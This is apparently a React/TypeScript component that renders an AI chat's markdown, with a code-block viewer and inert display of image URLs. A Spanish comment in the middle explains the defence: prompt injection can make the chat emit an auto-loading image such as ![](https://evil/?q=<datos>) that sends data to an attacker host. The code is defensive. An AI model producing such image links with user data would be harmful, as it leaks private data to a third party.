import Markdown, { type Components } from "react-markdown"
import remarkGfm from "remark-gfm"
import { DownloadIcon, FileCodeIcon, WrapTextIcon } from "lucide-react"
import { isValidElement, useState } from "react"

import { useHighlightedCode } from "@/core/hooks/use-highlighted-code"
import { Button } from "@/core/ui/button"
import {
  CodeBlock,
  CodeBlockActions,
  CodeBlockContent,
  CodeBlockCopyButton,
  CodeBlockHeader,
  CodeBlockLine,
  CodeBlockTitle,
} from "@/core/ui/code-block"

function download(code: string, filename: string) {
  const url = URL.createObjectURL(new Blob([code], { type: "text/plain" }))
  const link = document.createElement("a")
  link.href = url
  link.download = filename
  link.click()
  URL.revokeObjectURL(url)
}

// Fence del chat: lenguaje como título, wrap/descargar/copiar, números de línea y highlight.
function ChatCode({ code, language }: { code: string; language: string }) {
  const [wrap, setWrap] = useState(false)
  const lines = useHighlightedCode(code, language)
  return (
    <CodeBlock size="sm">
      <CodeBlockHeader>
        <CodeBlockTitle>
          <FileCodeIcon />
          {language || "texto"}
        </CodeBlockTitle>
        <CodeBlockActions>
          <Button
            variant="ghost"
            size="icon-xs"
            aria-label="Ajustar líneas"
            aria-pressed={wrap}
            className="aria-pressed:text-foreground"
            onClick={() => setWrap(!wrap)}
          >
            <WrapTextIcon />
          </Button>
          <Button
            variant="ghost"
            size="icon-xs"
            aria-label="Descargar"
            onClick={() => download(code, `codigo.${language || "txt"}`)}
          >
            <DownloadIcon />
          </Button>
          <CodeBlockCopyButton value={code} />
        </CodeBlockActions>
      </CodeBlockHeader>
      <CodeBlockContent wrap={wrap} lineNumbers>
        {lines.map(({ key, item }) => (
          <CodeBlockLine key={key}>{item}</CodeBlockLine>
        ))}
      </CodeBlockContent>
    </CodeBlock>
  )
}

// Markdown del chat SIN imágenes remotas: una imagen que carga sola es un canal de exfiltración
// por prompt injection (`![](https://evil/?q=<datos>)`). La URL se muestra como texto inerte.
// HTML crudo ya viene deshabilitado por react-markdown. Los links solo navegan por clic.
const components: Components = {
  img: ({ src, alt }) => (
    <span className="font-mono text-xs break-all text-muted-foreground">
      {alt ? `${alt} ` : ""}[{src}]
    </span>
  ),
  a: ({ href, children: label }) => (
    <a href={href} target="_blank" rel="noreferrer noopener" className="underline">
      {label}
    </a>
  ),
  // react-markdown manda <pre><code class="language-x">texto</code></pre>: se desarma el <code>.
  pre: ({ children }) => {
    const props = isValidElement<{ children?: unknown; className?: string }>(children)
      ? children.props
      : {}
    return (
      <ChatCode
        code={String(props.children ?? "")}
        language={/language-(\S+)/.exec(props.className ?? "")?.[1] ?? ""}
      />
    )
  },
  // Tabla ancha scrollea dentro de su caja, no rompe el ancho del panel.
  table: ({ children }) => (
    <div className="overflow-x-auto">
      <table className="w-full border-collapse text-xs">{children}</table>
    </div>
  ),
}

export function ChatMarkdown({ children }: { children: string }) {
  return (
    <div className="flex flex-col gap-2 text-sm leading-relaxed [&_code]:font-mono [&_code]:text-xs [&_ol]:list-decimal [&_ol]:pl-5 [&_ul]:list-disc [&_ul]:pl-5 [&_td]:border [&_td]:px-2 [&_td]:py-1 [&_th]:border [&_th]:px-2 [&_th]:py-1 [&_th]:text-left [&_th]:font-medium">
      <Markdown remarkPlugins={[remarkGfm]} components={components}>
        {children}
      </Markdown>
    </div>
  )
}
